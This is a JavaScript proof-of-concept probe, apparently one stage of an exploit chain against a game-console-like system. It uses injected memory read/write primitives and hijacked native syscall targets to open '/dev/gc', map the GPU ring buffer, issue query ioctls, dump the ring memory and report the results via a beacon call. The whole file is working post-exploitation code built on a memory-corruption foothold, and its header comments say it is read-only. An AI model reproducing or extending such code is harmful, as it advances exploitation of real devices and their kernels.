// probe284 — READ-ONLY inspection of the mapped GC ring + GC query ioctls.
// R0: open("/dev/gc", O_RDWR) -> fd
// R1: mmap(0, 0x4000, RW, SHARED, fd, 0) -> ring window
// R2: 5 x 4-byte query ioctls (0x4004812b/35/3a/3d/3e)
// finish: hex-dump the first 0x40 bytes of the ring window + query outputs.
// Nothing here writes to the ring, so it cannot desync the GPU.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

const P284_Q = [0x4004812b, 0x40048135, 0x4004813a, 0x4004813d, 0x4004813e];

let P284_path = 0, P284_outs = [];
let P284_fd = -1, P284_map = -1;
let P284_q = [-2, -2, -2, -2, -2];

function P284_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P284_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P284_path = P284_str('/dev/gc');
  P284_outs = P284_Q.map(() => {
    const p = malloc(0x10);
    for (let i = 0; i < 0x10; i++) write8(p + i, 0);
    return p;
  });
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P284_path, 2], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    return [
      { rax: 477, address: t.syscall_wrapper, args: [0, 0x4000, 3, 1, P284_fd, 0], tag: 'mmap' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const calls = [];
  for (let i = 0; i < P284_Q.length; i++) {
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [P284_fd, P284_Q[i], P284_outs[i]], tag: 'q' + i });
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    const v = P284_prev(1);
    P284_fd = v === null ? -1 : Number(v);
  }
  if (round === 1) {
    const v = P284_prev(1);
    P284_map = v === null ? -1 : Number(v);
  }
  if (round === 2) {
    for (let i = 0; i < P284_Q.length; i++) {
      const v = P284_prev(1 + i);
      P284_q[i] = v === null ? -2 : Number(v);
    }
  }
  return round + 1 >= 3;
}
function poc_finish() {
  const base = native_context.stage.backing;
  let ring = '';
  try {
    if (P284_map > 0) {
      for (let off = 0; off < 0x40; off += 4) {
        const w = read_uint32(read_memory(P284_map + off, 4, 'P284_R'), 0) >>> 0;
        ring += ('0000000' + w.toString(16)).slice(-8);
      }
    } else {
      ring = 'NOMAP';
    }
  } catch (e) {
    ring = 'ERR';
  }
  let qs = '';
  for (let i = 0; i < P284_Q.length; i++) {
    let v = 0;
    for (let j = 3; j >= 0; j--) v = v * 256 + stage_view.getUint8(P284_outs[i] - base + j);
    qs += `q${i}=${v.toString(16)}/r${P284_q[i]} `;
  }
  beacon('P284', `fd=${P284_fd}|map=0x${(P284_map >>> 0).toString(16)}|${qs}|ring=${ring}`);
}
